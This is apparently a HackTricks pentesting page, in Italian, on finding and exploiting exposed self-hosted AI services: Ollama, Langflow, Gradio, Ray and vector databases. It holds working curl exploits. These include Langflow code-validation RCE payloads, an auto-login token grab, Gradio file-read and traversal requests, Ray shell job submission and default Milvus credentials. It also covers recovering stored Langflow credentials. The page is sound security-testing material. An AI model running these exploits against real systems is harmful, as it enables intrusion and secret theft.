# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Servizi AI self-hosted esposti

{{#include ../banners/hacktricks-training.md}}

I team che sviluppano funzionalità di IA spesso gestiscono i propri runner di modelli, strumenti per creare agenti, interfacce demo, cluster di calcolo e database vettoriali. Molti di questi strumenti sono stati progettati per un laptop o una rete di laboratorio chiusa, quindi **non prevedono autenticazione per impostazione predefinita** oppure vengono distribuiti con una scorciatoia per l'autenticazione attivata. Quando un servizio del genere è raggiungibile da un aggressore, l'impatto rientra in genere in una di queste categorie:

- Uso gratuito di GPU e modelli, e furto di modelli privati.
- Furto di prompt, documenti ed embedding.
- Furto di segreti dall'ambiente del processo (chiavi dei provider LLM, credenziali cloud).
- Esecuzione di codice, perché alcune di queste API eseguono codice **come funzionalità**.

Questa pagina spiega come individuare questi servizi e cosa verificare per ogni tipo di API. Per rafforzare la sicurezza di un server di inferenza self-hosted e per la fuga di dati tramite `/slots` di llama.cpp, consulta [Framework di rischio per l'IA](AI-Risk-Frameworks.md#self-hosted-llm-inference-hardening). Per i file di modelli malevoli, consulta [Esecuzione di codice remoto tramite modelli IA](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Identificazione

Invia queste richieste senza credenziali. Una risposta JSON con i campi previsti identifica il prodotto e spesso anche la versione, indicando quali verifiche riportate di seguito sono pertinenti. Le porte sono quelle predefinite documentate o quelle usate negli esempi ufficiali di avvio esempi.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Prodotto | Porta comune | Richiesta non autenticata | Come identificarlo |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON della versione, elenco dei modelli locali |
| Langflow | 7860 | `GET /api/v1/version` | JSON della versione di Langflow |
| Gradio | 7860 | `GET /config` | Configurazione dell'app con la versione di Gradio e gli ID dei componenti |
| Dashboard di Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, elenco dei job inviati |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Valore heartbeat, versione di Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Versione di Qdrant, elenco delle raccolte |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Versione di Weaviate, classi |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Elenco delle raccolte oppure un errore di autenticazione |

Questi servizi sono spesso esposti anche dietro un proxy inverso con un prefisso di percorso (ad esempio `/ollama/` o `/ray/`); ripeti quindi le richieste con qualsiasi prefisso individuato nei bundle JavaScript o nella documentazione API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API di inferenza e gestione dei modelli senza autenticazione

I runner di modelli espongono solitamente una singola API REST che combina endpoint di inferenza e endpoint amministrativi. Ollama è un buon esempio. Non dispone di autenticazione integrata e, per impostazione predefinita, è in ascolto su `127.0.0.1:11434`, mentre `OLLAMA_HOST` modifica l'indirizzo di bind.<sup>[[1]](#references)[[15]](#references)</sup> L'immagine Docker ufficiale imposta `OLLAMA_HOST=0.0.0.0:11434` all'interno del container, dichiara `EXPOSE 11434` e non contiene alcuna istruzione `USER`, quindi il server viene eseguito come root nel container.<sup>[[16]](#references)</sup> `EXPOSE` non pubblica la porta sull'host, pertanto la raggiungibilità dall'host dipende dalla distribuzione. I comandi `docker run` documentati usano `-p 11434:11434`; Docker pubblica tale mappatura su tutte le interfacce dell'host, a meno che non venga specificato un IP host.<sup>[[17]](#references)[[18]](#references)</sup>

Cosa consentono a un utente malintenzionato i diversi gruppi di endpoint:<sup>[[2]](#references)</sup>

| Endpoint | Impatto in assenza di autenticazione |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Elenco dei modelli locali e caricati, inclusi i modelli personalizzati privati |
| `POST /api/show` | Dettagli del modello, inclusi il Modelfile, il template e il **prompt di sistema** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Inferenza gratuita sull'hardware della vittima |
| `POST /api/pull`, `/api/push` | Indurre il server a scaricare da un registro scelto dall'attaccante o a caricarvi un modello |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Creare, sovrascrivere o eliminare modelli |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Un elenco di modelli restituito senza credenziali dimostra già l'esposizione. I modelli personalizzati spesso contengono un prompt di sistema interno in `/api/show`. Un pull verso il tuo host dimostra che il server recupera i manifest da registri scelti dall'aggressore. Un `/api/push` verso il tuo registro trasforma l'esposizione in furto del modello. Non chiamare le route di creazione o eliminazione su obiettivi reali.

Anche i pull dai registri costituiscono una superficie d'attacco del parser, perché il server memorizza i blob utilizzando valori provenienti dal manifest remoto. In Probllama (CVE-2024-37032, corretta in Ollama 0.1.34), `digest` del manifest veniva usato come nome file senza convalida. Un registro malevolo poteva quindi scrivere file al di fuori della directory dei blob usando sequenze `../`. Il push di un manifest predisposto, il cui digest puntava a un file locale, ha fatto trapelare quel file al registro dell'aggressore. Wiz ha ottenuto RCE in Docker, dove il server viene eseguito come root, scrivendo una libreria condivisa e aggiungendola a `/etc/ld.so.preload`, poi chiamando `/api/chat` affinché un nuovo processo la caricasse.<sup>[[15]](#references)</sup> Quando un runner può eseguire pull da registri arbitrari, verifica come trasforma i campi del manifest in percorsi.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API che eseguono codice per progettazione

Correlato: [override del codice del workflow per richiesta in Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API di invio dei job

I framework di calcolo distribuito considerano l'esecuzione di codice la loro funzione principale. L'API Ray Jobs sulla porta del dashboard (8265) accetta un comando shell `entrypoint` e lo esegue sul cluster.<sup>[[19]](#references)</sup> La ricerca Oligo ShadowRay segnala che l'API Jobs non prevede autorizzazione e che il dashboard è in ascolto su `0.0.0.0`. La CVE-2023-48022 corrispondente è oggetto di contestazione, perché Ray è concepito per essere eseguito solo all'interno di una rete controllata.<sup>[[20]](#references)</sup> Ray ha aggiunto l'autenticazione facoltativa tramite token (`RAY_AUTH_MODE=token`) nella versione 2.52.0. Ray 2.59 la abilita per impostazione predefinita per i cluster locali avviati con `ray.init()`; `ray start --head` può comunque avviarsi senza autenticazione se non è disponibile un token. Ray documenta l'estensione dell'autenticazione predefinita nella versione 2.61, quindi verifica la versione distribuita e la modalità di avvio invece di presumere che il dashboard sia accessibile.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Anche i dashboard di questo tipo presentano route ausiliarie che vale la pena esaminare nelle versioni meno recenti. Prima di Ray 2.8.1, `/log_proxy?url=` recuperava qualsiasi URL HTTP(S) (SSRF verso i metadati cloud) e `/api/v0/logs/file` accettava un percorso `filename` arbitrario, entrambe senza autenticazione.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Endpoint di «convalida» del codice che eseguono definizioni di funzioni

Talvolta i builder di agenti che accettano componenti Python personalizzati «convalidano» il codice analizzandolo con `ast` ed eseguendo solo le definizioni delle funzioni con `exec()`. Questo non è sicuro. Python valuta **i decoratori e i valori predefiniti degli argomenti quando definisce la funzione**, quindi il codice inserito in quei punti viene eseguito anche se il corpo della funzione non viene mai eseguito. L'endpoint `POST /api/v1/validate/code` di Langflow funzionava in questo modo e non richiedeva autenticazione prima della versione 1.3.0 (CVE-2025-3248). Sollevando un'eccezione che contiene l'output del comando, l'endpoint restituisce l'output nella risposta:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Verifica la presenza di questo schema in qualsiasi endpoint che compili, analizzi staticamente o «controlli» il codice degli utenti e, come prova, preferisci una callback DNS.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Recuperare le variabili cifrate di Langflow

Dopo aver ottenuto l'esecuzione di codice nel processo Langflow, cerca il database e il segreto dell'istanza in `LANGFLOW_SECRET_KEY` oppure nel file `secret_key` generato.<sup>[[34]](#references)[[37]](#references)</sup> Il file è stato trovato in `/app/data/.cache/langflow/secret_key` in un container segnalato, ma entrambi i percorsi dipendono dalla distribuzione.<sup>[[34]](#references)</sup> Langflow cifra con Fernet le righe di tipo `Credential` nella tabella `variable`.<sup>[[34]](#references)[[36]](#references)</sup> Interroga queste righe e usa `user_id` per identificare il proprietario di ciascun segreto memorizzato.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Usa l'helper di decifratura della versione di Langflow installata, invece di passare direttamente il segreto dell'istanza a Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Fino alla versione 1.10.0, i segreti brevi (meno di 32 caratteri) generavano una chiave Fernet tramite `random` di Python inizializzato con un seed. Dalla versione 1.10.1, la nuova cifratura deriva la chiave con SHA-256, mentre `get_fernet_for_decryption()` può ancora leggere il testo cifrato precedente grazie a un ripiego con chiave legacy.<sup>[[34]](#references)[[35]](#references)</sup> I segreti più lunghi seguono un ramo separato con padding Base64, quindi la derivazione corretta dipende sia dalla lunghezza della chiave sia dalla versione.<sup>[[34]](#references)[[35]](#references)</sup> Per accedere successivamente dallo stesso container, consulta [esposizione dei socket di runtime](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) e [metadati dell'istanza cloud](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Percorsi di accesso automatico e token superuser predefinito

Spesso gli strumenti per un singolo utente includono una scorciatoia che fa accedere ogni visitatore come amministratore. In Langflow, quando `AUTO_LOGIN` è attivo, `GET /api/v1/auto_login` restituisce a chiunque lo chiami i token del superuser predefinito. Quando è disattivato, il percorso risponde `Auto login is disabled.`.<sup>[[23]](#references)</sup> Nelle versioni Langflow OSS dalla 1.0.0 alla 1.10.0 era attivo per impostazione predefinita (CVE-2026-9103). La concatenazione con il percorso autenticato di convalida del codice descritto sopra ripristina l'esecuzione di codice remoto senza autenticazione (CVE-2026-9198, segnalato da Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> I pacchetti delle versioni ufficiali attuali e le immagini Docker disattivano l'accesso automatico e richiedono una password superuser, ma nei rami di sviluppo è ancora attivo.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Anche senza esecuzione di codice, un token superuser consente l'accesso a tutti i flussi e alle credenziali dei provider memorizzate. Per un controllo dei prerequisiti correlato nei test automatizzati, consulta [Bot di penetration testing IA black-box sul Web](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Percorsi di distribuzione file e RPC nelle interfacce demo di ML

I framework per demo ML distribuiscono i file caricati e generati tramite un percorso generico e consentono al frontend di richiamare helper dei componenti sul server. Gradio espone `/config`, `/upload` e `/file=<path>` a questo scopo.<sup>[[5]](#references)</sup> Vale la pena testare due schemi in qualsiasi framework simile:

- **Traversal da una sottocartella di upload:** se il percorso dei file verifica soltanto che il percorso inizi all'interno della cartella temporanea, carica un file per creare una sottocartella, quindi risali verso l'esterno usando `../` o `%2e%2e%2f`. Gradio dalla versione 4.0 alla 4.10 (CVE-2023-51449) era vulnerabile a questo attacco.<sup>[[26]](#references)[[27]](#references)</sup> Invia la richiesta con `curl --path-as-is` per evitare che il client normalizzi il percorso.
- **Dispatch arbitrario di metodi:** un endpoint che chiama `getattr(component, fn_name)` con input dell'utente consente all'aggressore di richiamare helper interni. Prima della versione 4.13.0, `/component_server` di Gradio faceva proprio questo. Nelle versioni dalla 4.3 alla 4.12, `move_resource_to_block_cache` copiava qualsiasi file locale nella cache, da cui era possibile scaricarlo con `/file=`. Nelle versioni dalla 3.47 alla 3.50.2, altri helper consentivano la lettura di file e un SSRF con lettura completa.<sup>[[26]](#references)[[28]](#references)</sup> Un server corretto risponde `Function not found.` per gli helper non contrassegnati come funzioni server.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Su Hugging Face Spaces, i segreti dello Space sono variabili d'ambiente, quindi `/proc/self/environ` è il file più prezioso. Horizon3 lo ha letto con un'intestazione HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Database vettoriali usati dalla RAG

La RAG memorizza in un database vettoriale frammenti dei documenti originali, i relativi embedding e metadati; poi l'assistente inserisce nel prompt i risultati più pertinenti. L'accesso in lettura espone quindi il **testo in chiaro dei documenti privati**. L'accesso in scrittura consente all'aggressore di inserire frammenti che in seguito vengono recuperati nei prompt di altri utenti: si tratta di una prompt injection indiretta persistente (vedi [Prompt IA](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Per i database vettoriali self-hosted, verifica se è configurata l'autenticazione o se è abilitato l'accesso anonimo:

- **Qdrant**: le istanze distribuite autonomamente sono in ascolto su tutte le interfacce senza autenticazione. Se configurata, la chiave va nell'intestazione `api-key` o in `Authorization: Bearer`. Possono essere disponibili chiavi di sola lettura e limitate per raccolta.<sup>[[11]](#references)</sup>
- **Chroma**: l'autenticazione è disabilitata per impostazione predefinita. L'autenticazione tramite token usa `Authorization` o `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: quando è abilitato l'accesso anonimo, le richieste senza credenziali vengono autenticate come `user: anonymous` e ottengono le autorizzazioni assegnate a quell'utente.<sup>[[30]](#references)</sup>
- **Milvus**: l'autenticazione è disattivata, a meno che `common.security.authorizationEnabled` non sia impostato su `true`. Quando è attiva, l'utente predefinito `root` ha la password `Milvus` e il formato del token è `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Una risposta contenente dati privati senza credenziali indica un'esposizione. Se l'autenticazione è abilitata, valuta separatamente eventuali account predefiniti non modificati:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Verifica se i payload contengono testo di documenti, identificatori utente o nomi di tenant. Per dimostrare l'accesso in scrittura senza compromettere i dati di produzione, crea ed elimina immediatamente una raccolta vuota con un nome esplicito, e fallo solo se l'ambito lo consente.

Anche su questi server l'autenticazione può arrivare troppo tardi. Nel server Python FastAPI di Chroma (dalla versione 1.0.0 almeno fino alla 1.5.8, CVE-2026-45829), la route di creazione delle raccolte costruiva la funzione di embedding fornita dal client prima del controllo di autenticazione. Una configurazione che faceva riferimento a un modello Hugging Face controllato da un utente malintenzionato con `trust_remote_code: true` eseguiva il codice dell'attaccante anche quando la richiesta veniva rifiutata. Il frontend Rust non era interessato.<sup>[[32]](#references)</sup> Quando una richiesta include la configurazione di un modello o di un plugin, testala senza credenziali e verifica se viene effettuata una richiesta in uscita verso il repository del modello.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Domande frequenti su Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Documentazione dell'API di Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [README di Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Codice sorgente di Langflow - endpoint API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Codice sorgente di Gradio - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Codice sorgente di Gradio - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Codice sorgente di Ray - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, versioni 2.6.3 e 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Codice sorgente di Chroma - valori predefiniti del client Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Codice sorgente di Chroma - route del server FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Sicurezza](https://qdrant.tech/documentation/security/)
- [12] [Specifiche OpenAPI di Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Specifiche OpenAPI di Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Connessione al server Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: vulnerabilità di esecuzione di codice remoto in Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile di Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Documentazione Docker di Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [API REST di Ray Jobs](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: la prima campagna di attacchi nota contro carichi di lavoro AI sfruttati attivamente in natura](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Autenticazione con token Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Non sicuro a qualsiasi velocità: abuso di Python Exec per ottenere RCE non autenticata in Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Codice sorgente di Langflow - router di accesso](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Sfruttamento delle vulnerabilità di lettura dei file in Gradio per sottrarre segreti dagli Spaces di Hugging Face](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Avviso di sicurezza Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit di correzione di Gradio per `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Autenticazione nativa di Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Autenticazione](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Autenticare l'accesso degli utenti](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast servito prima dell'autenticazione](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Bollettino di sicurezza IBM - Esecuzione di codice remota non autenticata tramite bypass dell'accesso automatico e convalida del codice (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Avviso Langflow — derivazione debole della chiave Fernet e recupero delle credenziali](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Derivazione della chiave di autenticazione e sorgente di decrittazione di Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Origine di archiviazione delle variabili Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — stesso aggressore, porta diversa](https://www.vulncheck.com/blog/microsoft-secret-hunter)
